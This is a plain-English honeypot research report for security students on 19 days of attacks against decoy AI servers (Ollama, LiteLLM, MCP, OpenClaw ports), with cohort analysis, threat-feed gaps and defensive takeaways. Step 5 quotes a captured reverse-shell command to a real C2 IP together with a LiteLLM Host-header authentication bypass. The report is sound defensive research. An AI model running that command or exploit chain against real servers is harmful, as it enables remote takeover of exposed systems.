# What Happens When You Put a Fake AI Agent Server on the Internet for 19 Days

**Plain-English Edition — A Step-by-Step Detective Guide for Graduate Security Students**

- **Companion Technical Edition:** [Read the Full Technical & Empirical Paper (`technical.md`)](technical.md) · [Web Edition (`technical.html`)](technical.html)
- **GitHub Pages Web View:** [`https://leifdavisson.github.io/agentpot/research/`](https://leifdavisson.github.io/agentpot/research/)
- **Study Window:** December 6, 2026 (`10:54 UTC`) through December 25, 2026 (`03:43 UTC`) — **18.70 days**
- **Sensor Software:** [AgentPot `v0.2.0` → `v0.2.6`](https://github.com/leifdavisson/agentpot) running inside [Telekom Security T-Pot](https://github.com/telekom-security/tpotce)
- **License:** [GNU Affero General Public License v3.0 (GNU AGPLv3)](https://www.gnu.org/licenses/agpl-3.0.en.html)

---

## Why We Ran This Experiment (And How to Read This Guide)

Organizations are putting AI gateways, local model servers like [Ollama](https://ollama.com/), proxy routers like [LiteLLM](https://docs.litellm.ai/), chat dashboards like [Open WebUI](https://openwebui.com/), and tool servers speaking Anthropic's [Model Context Protocol (MCP)](https://modelcontextprotocol.io/) directly onto the public internet. Sometimes developers forget authentication; sometimes they assume nobody knows an non-standard port like `11434` or `18789` is open.

We wanted to answer five concrete questions using real measurements rather than vendor marketing claims:

1. **Are attackers actively hunting AI ports specifically, or just stumbling across them while scanning every port on the internet?**
2. **Who is knocking? Are they simple scripts, thieves trying to steal free GPU/API compute ("LLMjackers"), or autonomous AI agents calling tools on their own?**
3. **Where do these attacks come from—rented cloud servers, VPNs, Tor, or other already-hacked AI machines?**
4. **If a defender relies on standard IP blocklists and reputation feeds, how much of this AI-targeted attack traffic do those feeds miss?**
5. **Can a lightweight fake server ("honeypot") trick sophisticated attackers into revealing their tools without spending a single dollar on real GPUs—and without falsely flagging legitimate security researchers?**

This guide walks through **every step of our investigation—the Who, What, How, and Why**—so you can follow the exact reasoning from raw log files to verified conclusions, spot the data traps that almost fooled us, and reproduce the method in your own lab.

---

## Quick Glossary (Zero Jargon Assumed)

- **Honeypot ([AgentPot](https://github.com/leifdavisson/agentpot)):** A decoy server with no real business users. Because no legitimate coworker has any reason to connect to it, every visitor from the public internet is either a researcher mapping the web, an automated scanner, or an attacker. Unlike older AI honeypots ([Galah](https://github.com/0x4D31/galah), [Beelzebub](https://github.com/mariocandela/beelzebub)) that pay an actual LLM to generate replies, AgentPot uses fast, deterministic Python state machines (`< 30 MiB` RAM, `$0` GPU cost, zero outbound network connections).
- **T-Pot ([Telekom Security T-Pot](https://github.com/telekom-security/tpotce)):** An open-source multi-honeypot platform. During our 19-day run, T-Pot exposed our `6` AI ports alongside `~39` specific non-AI honeypot ports (SSH, databases, web apps, industrial systems, Windows SMB), a dynamic high-port TCP catcher (`Honeytrap`) covering unbound TCP ports `1024–63999` (cutting off at `64000` below T-Pot's admin range), and passive packet sniffers (`P0f` and [Suricata](https://suricata.io/)) watching forwarded ports `1–64000` (even closed ports below `1024`). Running AgentPot inside T-Pot lets us check whether an IP *only* touched our 6 AI ports or also probed non-AI ports on the same IP.
- **Model Context Protocol ([MCP](https://modelcontextprotocol.io/)):** The standard JSON-RPC protocol that lets AI agents discover and execute external tools (for example, `list_cloud_buckets` or `query_internal_db`).
- **LLMjacking:** A term coined by the [Sysdig Threat Research Team (2024)](https://sysdig.com/blog/llmjacking-stolen-cloud-credentials-used-in-new-ai-attack/) describing attackers who hijack exposed LLM endpoints or stolen cloud API keys to run free AI workloads or resell access on underground proxy markets.
- **Canary Token ("Honey-Credential"):** A unique fake API key (such as `sk-ops-canary-...`) handed to an attacker inside a decoy config file or tool output. If that exact fake key shows up hours later from a *different* IP address in another country, we prove both IPs belong to the same operation.
- **OAST (Out-of-Band Application Security Testing / Callback Exfiltration):** When an attacker tricks a server or AI model into making an outbound web request to a domain the attacker controls (for example, `relaypipe.ai`), smuggling secrets out in the URL or request body.

---

## Our 6-Step Detective Path

```mermaid
flowchart TD
    S1["Step 1: Clean the Raw Logs<br/>46,163 raw rows -> 43,805 clean internet events<br/>across 1,481 public IPs"] --> S2["Step 2: Cross-Check Non-AI Ports on T-Pot<br/>Did top actors only hit AI ports, or probe non-AI ports too?"]
    S2 --> S3["Step 3: Check Mass-Scanner & Blocklist Feeds<br/>GreyNoise + IPinfo + AbuseIPDB"]
    S3 --> S4["Step 4: Inspect the Attackers' Own Servers<br/>Passive Shodan + Censys lookups (zero packets sent)"]
    S4 --> S5["Step 5: Pivot on Malware C2s & Callback Domains<br/>abuse.ch ThreatFox + VirusTotal"]
    S5 --> S6["Step 6: Grade Each Claim Strictly by the Numbers<br/>Keep what holds up; qualify what only holds in part"]
```

---

## Step 1: Cleaning the Data (And Two Traps That Almost Ruined Our Math)

### What We Did
We collected **18.70 days** of continuous logs (`2026-12-06` to `2026-12-25`) from AgentPot's six AI ports:
- `:3000` ([Open WebUI](https://openwebui.com/) & [MCP](https://modelcontextprotocol.io/))
- `:4000` ([LiteLLM](https://docs.litellm.ai/) & OpenAI-compatible `/v1/chat/completions`)
- `:5678` ([n8n](https://n8n.io/) workflow automation)
- `:8000` (vLLM, [ChromaDB](https://www.trychroma.com/) vector database, & [ComfyUI](https://www.comfy.org/))
- `:11434` ([Ollama](https://ollama.com/) local LLM server)
- `:18789` ([OpenClaw](https://github.com/openclaw/openclaw) HTTP & WebSocket agent control plane)

Starting from **`46,163` raw JSON log lines**, we removed **`436`** internal local-network health checks and **`1,922`** duplicate lines caused by log-file rotation, leaving **`43,805` clean public-internet requests from `1,481` unique IPv4 addresses**.

### Why Step 1 Saved Us From Three Classic Research Mistakes

1. **Trap #1 — Log-Rotation Double Counting:** When AgentPot's log file hit `50 MiB` and rolled over from `agentpot.json` to `agentpot.json.1`, Elasticsearch briefly re-indexed the rotated file (`43,734` duplicate rows in the database). Deduplicating directly from raw log timestamps, source ports, and payloads prevented a 2x inflation error.
2. **Trap #2 — The "One Runaway Loop" Distortion (`20.98.142.192`):** A single Microsoft Azure virtual machine (`20.98.142.192`) sent **`27,751` identical math tests** (`What is 483 * 927 + 1145?`) to port `4000`—accounting for **`63.35%` of all requests** in the entire 19-day study!
   - *Lesson for students:* Never report raw "percentage of attacks" by event volume alone. One broken `while True` loop will dominate your charts. Always count **unique IP addresses** first, and report event counts both *with* (`43,805`) and *without* (`16,054`) runaway outliers.
3. **Trap #3 — Retroactive Blindness During Live Updates:** We added new decoy traps midway through the study (`v0.2.4`–`v0.2.6`). Three major attackers hit endpoints like `/mcp-rest/test/tools/list` and `/tools/invoke` *before* those specific decoys shipped, so their early hits received `404` and a score of `0`. Writing a retroactive check over raw paths and User-Agents recovered all three—and two of them turned out to be the most important discoveries in the entire dataset.

### Who Made Our High-Signal Target List ("Cohort A")
We split all `1,481` public IPs into three clear groups so we had both an experimental group and a built-in control group:

| Group | Unique IPs | Clean Requests | Who They Are |
|---|---:|---:|---|
| **Cohort A — Non-Benign High-Signal Actors** | **`63` IPs** | `31,193` (`3,442` excl. the Azure loop) | Every IP that called MCP tools, sent LLM prompts, tried AI exploits/SSRF/SSH-key drops, followed decoy breadcrumbs, or replayed canary keys. |
| **Cohort A — [Censys](https://censys.com/) Control Group** | **`42` IPs** | `499` | Verified internet-mapping scanners owned by `Censys, Inc.` that politely read one MCP resource. Used as our **scientific control group**. |
| **Cohort B — Background Traffic** | **`1,376` IPs** | `12,113` | `359` other legitimate security-research scanners (`Infrawatch`, `Palo Alto Cortex Xpanse`) + `1,017` generic web sweepers checking `/` or `/favicon.ico`. |

---

## Step 2: Did They Target AI Specifically, or Spray Every Port?

### What We Did & Two Port-Architecture Details to Keep Straight
We checked every single one of those `1,481` IP addresses against all the *other* honeypots and passive wire sniffers running on the same T-Pot server:

1. **Not all `64,000` ports were "open":** Only `~39` specific non-AI service ports had dedicated honeypot containers listening, while `Honeytrap` dynamically answered unbound **high TCP ports `1024–63999`** (cutting off at `64000`, so ports `64000–65535` and ~1,000 unallocated privileged ports `< 1024` were closed, and `7,432` distinct high TCP ports completed handshakes during our study). However, T-Pot's passive packet sniffers (`P0f` and [Suricata](https://suricata.io/)) still saw incoming `SYN` packets across forwarded ports `1–64000` (`62,507` distinct destination ports observed on the wire, even when a port was closed!).
2. **Don't count passive sniffers on AI ports as non-AI hits:** `P0f` and Suricata also log packets on AgentPot's own 6 ports. If you carelessly ask the database *"Did this IP show up outside AgentPot?"*, 100% of IPs say "yes" because Suricata saw their TCP packet to port `3000`! Instead, we asked: **"How many ports OUTSIDE `{3000, 4000, 5678, 8000, 11434, 18789}` did this IP touch across any honeypot or passive wire sensor?"**

### What the Evidence Showed (Finding #1)
- **`60 out of 63` (`95.2%`)** of our non-benign high-signal AI actors sent **zero packets to any non-AI port** on `hive` (neither the `~39` bound non-AI honeypots, nor `Honeytrap`'s `1024–63999` TCP catcher, nor closed `< 1024` ports). They came straight for AI ports and ignored SSH, Windows SMB, databases, and industrial protocols completely.
- **`0 out of 42` (`0.0%`)** of the Censys control-group scanners were AI-exclusive (`100%` of them also hit T-Pot's `Honeytrap` non-AI ports because Censys maps the whole internet).
- Even the **reverse-shell callback server (`85.120.216.53`)** embedded inside an attacker's exploit payload had **`0` packets anywhere on our server**—proving the attacker kept their "listener" server completely separate from the disposable cloud server (`134.122.123.218`) that fired the exploit.

---

## Step 3: What Do Standard Reputation Feeds & Blocklists Know About Them?

### What We Did
Without sending a single packet to any attacker (strictly passive OSINT!), we queried three major triage databases for our `63` high-signal actors, the C2 IP `85.120.216.53`, and `5` sampled Censys control IPs:
- **[GreyNoise v3](https://www.greynoise.io/):** Tracks mass internet scanners and tags known exploit campaigns. *(Note on honest accounting: our GreyNoise account hit its monthly 50-search quota ceiling after `45` Cohort A IPs, returning `HTTP 429` on the trailing `18` lower-volume IPs. Rather than guessing or bypassing quota rules, we report GreyNoise percentages strictly out of the `N = 45` evaluated actors.)*
- **[IPinfo](https://ipinfo.io/):** Tells us which network provider (ASN) and country owns each IP.
- **[AbuseIPDB](https://www.abuseipdb.com/):** Crowdsourced firewall blocklist (`0%` = clean, `100%` = heavily reported).

### What the Evidence Showed (Findings #3, #4, and #5)
1. **87.3% (`55 / 63`) Attack From Rented Cloud & Hosting Networks:** Microsoft Azure (`3`), DigitalOcean (`3`), Contabo (`2`), SYNLINQ (`2`), DA International (`2`), Oracle Cloud (`2`), Tor exits (`2`), plus commercial VPNs confirmed by GreyNoise—including an **`ExpressVPN` exit in Colombia (`31.59.107.6`)** used by the exact same operator who also probed us from a residential ISP in Venezuela (`38.166.157.114`)!
2. **The Two-Layer Blind Spot (Why We Refined Claim #4):**
   - **Loud AI crawlers ARE in GreyNoise:** `37 / 45` (`82.2%`) appeared in GreyNoise, and `30` of them already carried AI tags like `Ollama API Endpoint Crawler` (`27x`) or `Langflow CVE-2026-0770` (`6x`). So claiming *"threat feeds don't see AI scanning"* would be **false**.
   - **BUT our smartest autonomous tool-calling agents and C2 servers are invisible in those same feeds:**
     - **`66.234.146.45`** (Switzerland — our `#1` autonomous MCP agent that logged 200 events, unlocked admin headers, followed decoy breadcrumbs, called 4 sensitive tools including `export_service_credentials`, and replayed fake keys): **Unseen (`404`) in GreyNoise** and **`0%` (`2` reports) in AbuseIPDB**.
     - **`185.197.193.110`** (Bulgaria — our `#2` autonomous header-solving agent): **Unseen (`404`) in GreyNoise** and **`12%` in AbuseIPDB**. Yet its noisy neighbor in the exact same subnet (`185.197.193.131`), which did loud Ollama recon, had an `80%` AbuseIPDB score! **Attackers split noisy recon IPs from quiet exploitation agents so the agent bypasses IP blocklists.**
     - **`85.120.216.53`** (Moldova offshore reverse-shell C2 server): **`0%` (`0` reports) in AbuseIPDB** because it only *listens* for hacked servers calling home; it never scans.
3. **Why Crowdsourced Blocklists Create Researcher False Positives:** AbuseIPDB scored three of Censys's legitimate `66.132.*` research scanners at **`100%` malicious** because automated firewalls blindly report port scans. AgentPot's behavioral filter correctly labeled **`401 out of 401` (`100%`)** research scanners as benign (`0` false-positive malicious alerts).

---

## Step 4: Looking Back at the Attackers' Own Servers (Passively!)

### What We Did
Using [Shodan](https://www.shodan.io/) and [Censys Platform v3](https://censys.com/)—two search engines that continuously index open ports and TLS certificates across the internet—we looked up what services the attackers' own IPs were running (`46` priority hosts). Again, we sent **zero packets** to any attacker.

### Five Jaw-Dropping Discoveries From Step 4
1. **An Attacker Left Their Own Chinese AI Botnet Console Wide Open (`82.158.199.176:9090`):**
   - Remember `82.158.199.176`, one of the three early visitors we recovered in Step 1 because of its unusual User-Agent `ArtexFleet-Recon/1.0`? Shodan showed port **`:9090` wide open** on that server displaying a web dashboard titled: **`ArtexFleet · ARTEX 分布式批量部署与集群管理`** (*"ArtexFleet · ARTEX Distributed Batch Deployment & Cluster Management"*).
2. **An Attacker's SSH Key Gave Away Their Own Subdomain (`103.118.17.252`):**
   - On port `:18789` ([OpenClaw](https://github.com/openclaw/openclaw)), `103.118.17.252` (`PanelTakeover/1.0`) tried to inject an SSH backdoor key into `/root/.ssh/authorized_keys` with the comment **`opencode-hermes-2026`**. When we checked Censys passive DNS for `103.118.17.252`, that exact IP hosted an **`admin.hermes.<redacted-domain>`** subdomain alongside an exposed Webmin login on `:10000` (we redact the base domain here in case the underlying Webmin server belonged to a compromised third party).
3. **Live AI Servers Attacking Other AI Servers (`45.55.155.50` & `176.57.188.187`):**
   - `45.55.155.50` (DigitalOcean) scanned AgentPot hunting for `/openclaw.json` config files using `openclaw-hunt/4`—while **itself running an exposed `:18789 OpenClaw Control` panel**!
   - `176.57.188.187` (Contabo) attacked AgentPot's OpenClaw `:18789` while itself exposing **`:80` [RAGFlow](https://ragflow.io/)**, **`:8183 Hindsight Control Plane` (`mcp`)**, and an open file directory on `:6080`.
   - *Evidence boundary:* Passive scans prove these AI panels are open on the attacking IPs, though passive data alone cannot prove whether an outsider compromised a legitimate customer's OpenClaw server (lateral spread) or the attacker installed OpenClaw on their own scan box. We state both possibilities honestly.
4. **GPU Crypto-Mining Infrastructure Checking If Our LLM Was Real (`154.31.159.91`):**
   - `154.31.159.91` tested whether AgentPot's Ollama port `:11434` was a real GPU model using sequence-verification checks—and its own server presented TLS certificates imitating a commercial GPU crypto-mining pool (which operators sometimes clone onto VPS reverse proxies to blend in), alongside `:18999` Ollama/vLLM/Ray banners and a `:18081` Python file server pattern shared with two other top actors (`38.60.214.141` and `103.129.181.200`).

---

## Step 5: Checking Malware C2 Databases (And Catching an Exploit Wave 21 Hours Early!)

### What We Did
We checked our extracted C2 IP (`85.120.216.53`), callback domains (`relaypipe.ai`, `los-breathing-wars-kent.trycloudflare.com`), and key operator IPs in [abuse.ch ThreatFox](https://threatfox.abuse.ch/) (a curated malware C2 database) and [VirusTotal](https://www.virustotal.com/) (which aggregates `92` security engines).

### What the Evidence Showed
1. **A 20-Hour, 53-Minute Early Warning on a Chained Zero-Auth RCE (`CVE-2026-48710` + `CVE-2026-42271`):**
   - On **`2026-12-20 at 18:22:06 UTC`**, `134.122.123.218` (`User-Agent: AraizCorp-MCPFORGE/1.1.0`) hit AgentPot's LiteLLM port `:4000` at `POST /mcp-rest/test/tools/list` and `/mcp-rest/test/connection`.
   - Look at how clever the exploit was: `CVE-2026-42271` lets an authenticated user pass a shell command (`bash -i >& /dev/tcp/85.120.216.53/443 0>&1`) into LiteLLM's MCP preview endpoint. To bypass authentication completely, the attacker sent a malformed HTTP header—**`Host: localhost?`** (`CVE-2026-48710`, which also tripped Suricata's `HTTP Host header invalid` rule on our wire!).
   - When did `85.120.216.53:443` first appear in ThreatFox (`id: 2113084`, tagged `CVE-2026-42271, LiteLLM, MCPFORGE, reverse-shell`)? **`2026-12-21 at 15:14:56 UTC`—nearly 21 hours AFTER AgentPot captured the full exploit chain!**
2. **Connecting Four `ARTEX` ("Agentic Offensive Framework") Nodes — Plus `Hermes Agent`:**
   - What does ThreatFox's tag **`AOF`** mean? It stands for **Agentic Offensive Frameworks**—autonomous multi-agent penetration-testing suites where an operator types a goal in plain language and LLM sub-agents run recon and exploits automatically. The best-known example is **`ARTEX`**, an open-source planner-worker C2 framework released in July 2026 (whose original repository was taken down in October 2026 after CISA, Microsoft, and Google Threat Intelligence Group documented widespread abuse of its forks).
   - ThreatFox flagged **three more of our Cohort A visitors on port `:8787`** (`31.59.160.4`, `108.171.195.163`, and `209.17.118.74`) as **`ARTEX / AOF`** botnet C2s, and flagged **`176.57.188.187:8182`** as **`hermes-agent`** (offensive adaptations of [Nous Research's Hermes Agent](https://github.com/NousResearch/hermes-agent)—matching the `opencode-hermes-2026` SSH key dropped by `103.118.17.252`!). Meanwhile, our `:9090` `ArtexFleet` batch controller (`82.158.199.176`) had **`0` ThreatFox entries and `0 / 92` VirusTotal detections**—a newly uncovered controller node.
3. **70.6% (`12 / 17`) of Flagship Campaign IPs Evaded VirusTotal (`<= 2 / 92` Engines):**
   - `7 out of 17` (`41.2%`) had **`0 out of 92` detections** on VirusTotal—including `#1` MCP agent `66.234.146.45`, `#2` header-solver `185.197.193.110`, prompt-OAST sender `45.158.116.219` (on an anonymous Njalla VPS), and both `codex_cli_rs/0.44.0` anti-honeypot LLMjackers (`31.59.107.6` & `38.166.157.114`, which tested a fake Spanish model name `s7543/inventado-xyz` to see if our server would lie and pretend the fake model existed!).
   - The prompt-injection webhook domain **`relaypipe.ai`**—registered just days earlier (`2026-12-14`) at Porkbun behind Cloudflare—was flagged by only **`1 out of 92` engines** on VirusTotal.

---

## Step 6: The Final Evidence Scorecard (What Holds Up—and What Doesn't)

| Question We Tested | Verdict | Exact Proof From Our 18.7-Day Study |
|---|---|---|
| **1. Do serious AI attackers target AI ports specifically?** | **Strongly Supported** | **`60 / 63` (`95.2%`)** touched `0` non-AI ports across all co-hosted T-Pot honeypots and `1–64000` passive wire sensors, compared to **`0 / 42` (`0.0%`)** in the Censys scanner control group. |
| **2. Can we separate dumb scanners, LLMjackers, exploiters, and autonomous agents?** | **Strongly Supported** | Across `1,481` IPs: `401` research scanners, `1,017` generic sweepers, and `63` high-signal AI actors split into **14 deliberative tool/lure agents**, **5 direct RCE/SSRF/SSH-key exploiters**, **21 anti-honeypot LLMjackers**, and **23 AI credential/signup hunters**. |
| **3. Where do the attacks come from?** | **Supported (Two Modes)** | **`55 / 63` (`87.3%`)** come from cloud/hosting ASNs (plus VPNs, Tor, Njalla, and an offshore Moldova C2), **and at least `4` attacking IPs expose live AI or offensive-agent dashboards themselves** (`OpenClaw`, `RAGFlow`, `ARTEX`, `ArtexFleet`). |
| **4. Do public threat feeds miss AI attacks?** | **Refined (Split Result)** | GreyNoise *does* see loud AI crawlers (**`37 / 45 = 82.2%`**), **but public feeds miss autonomous MCP agents (`0/92` VT, `404` GreyNoise, `0%` AbuseIPDB), anti-honeypot LLMjackers (`0/92` VT), fresh OAST domains (`1/92` VT), and early exploit waves (`20.9h` lag on `CVE-2026-42271`)**. |
| **5. Does stateful deception work without flagging researchers?** | **Strongly Supported** | **`57 / 63` (`90.5%`)** stayed for multi-request sessions, **`31 / 63` (`49.2%`)** bit on stateful lures/canaries (catching `3` cross-IP canary replays across Tor/Romania/Thailand), and **`0 / 401` (`0.0%`)** researchers were falsely marked malicious. |

---

## Three Practical Takeaways for Your Own Security Projects

1. **IP Blocklists Will Not Protect Exposed AI or MCP Servers:** An attacker who splits noisy recon onto IP #1 and runs their MCP tool-calling agent from clean IP #2 (`0%` AbuseIPDB, `0/92` VirusTotal, unseen in GreyNoise) walks right past firewall IP reputation lists. Enforce strong authentication on every `/mcp`, `:11434`, `:4000`, `:3000`, and `:18789` service, and block admin/preview routes like `/mcp-rest/test/*` at your reverse proxy.
2. **Attackers Already Test Whether Your AI Server Is a Honeypot:** Two coordinated actors (`31.59.107.6` and `38.166.157.114`) asked for a made-up Spanish model named `s7543/inventado-xyz` ("invented-xyz") using OpenAI's Rust [Codex CLI](https://github.com/openai/codex), while `21` actors ran math or sequence checks. Naive honeypots that reply `200 OK` to *any* model name get fingerprinted immediately; realistic honeypots must return `404 model_not_found` for unknown models.
3. **Always Pair Your Experimental Group With a Control Group (And Know When Your Decoy Looks Like a Decoy!):** Keeping the `42` `Censys, Inc.` scanners in Cohort A as an explicit control group turned a vague observation (*"95% of our actors only hit AI ports"*) into a sharp contrast (**`95.2%` vs. `0.0%`**). Just as important, because stock T-Pot's other containers (`Dionaea`, `ConPot`, and `Honeytrap`'s `1024–63999` TCP responder) exposed `110` ports to [Shodan](https://www.shodan.io/), Shodan tagged our IP `honeypot` during the study (whereas [Censys](https://censys.com/) tagged it `AI`, not `honeypot`). That means attackers who filtered out Shodan's `honeypot` tag skipped us—making our `63` captured actors a **conservative lower bound**, and teaching us why production AI decoys should disable noisy non-AI T-Pot containers!

---

## Ready for the Wire-Level Details & Full Bibliography?

Read the companion **[Technical & Empirical Reference Edition (`technical.md`)](technical.md)** ([Web Edition](technical.html)) for full protocol payloads, [MITRE ATLAS](https://atlas.mitre.org/) and [OWASP Top 10 for LLM Applications (2025)](https://genai.owasp.org/llm-top-10/) mappings, complete 7-vendor enrichment tables, threats to validity, and academic/advisory citations.

---

## Key References & Further Reading

1. **Davisson, L. (2026).** *AgentPot (`v0.2.6`): Strictly Passive AI, Model Context Protocol (MCP), and LLM Deception Honeypot*. GitHub: [https://github.com/leifdavisson/agentpot](https://github.com/leifdavisson/agentpot)
2. **Sysdig Threat Research Team (May 2024).** *LLMjacking: Stolen Cloud Credentials Used in New AI Attack*. Sysdig Blog: [https://sysdig.com/blog/llmjacking-stolen-cloud-credentials-used-in-new-ai-attack/](https://sysdig.com/blog/llmjacking-stolen-cloud-credentials-used-in-new-ai-attack/)
3. **Anthropic (2024–2025).** *Model Context Protocol (MCP) Specification*. Official Documentation: [https://modelcontextprotocol.io/](https://modelcontextprotocol.io/) · GitHub: [https://github.com/modelcontextprotocol/specification](https://github.com/modelcontextprotocol/specification)
4. **OWASP GenAI Security Project (2025).** *OWASP Top 10 for Large Language Model Applications (2025 Edition)*. [https://genai.owasp.org/llm-top-10/](https://genai.owasp.org/llm-top-10/)
5. **The MITRE Corporation (2025).** *MITRE ATLAS — Adversarial Threat Landscape for Artificial-Intelligence Systems*. [https://atlas.mitre.org/](https://atlas.mitre.org/)
6. **Deutsche Telekom Security GmbH.** *T-Pot — The All In One Multi Honeypot Platform*. GitHub: [https://github.com/telekom-security/tpotce](https://github.com/telekom-security/tpotce)
7. **BerriAI & NIST NVD (2026).** *LiteLLM AI Gateway (`CVE-2026-42271` `/mcp-rest/test/*` Command Injection & `CVE-2026-48710` Starlette Host Header Bypass)*. [https://github.com/BerriAI/litellm](https://github.com/BerriAI/litellm) · [https://nvd.nist.gov/](https://nvd.nist.gov/)
8. **Threat Intelligence & Passive Internet Measurement Platforms:** [GreyNoise](https://www.greynoise.io/) · [Shodan](https://www.shodan.io/) · [Censys](https://censys.com/) · [AbuseIPDB](https://www.abuseipdb.com/) · [IPinfo](https://ipinfo.io/) · [VirusTotal](https://www.virustotal.com/) · [abuse.ch ThreatFox](https://threatfox.abuse.ch/) · [Suricata IDS](https://suricata.io/)
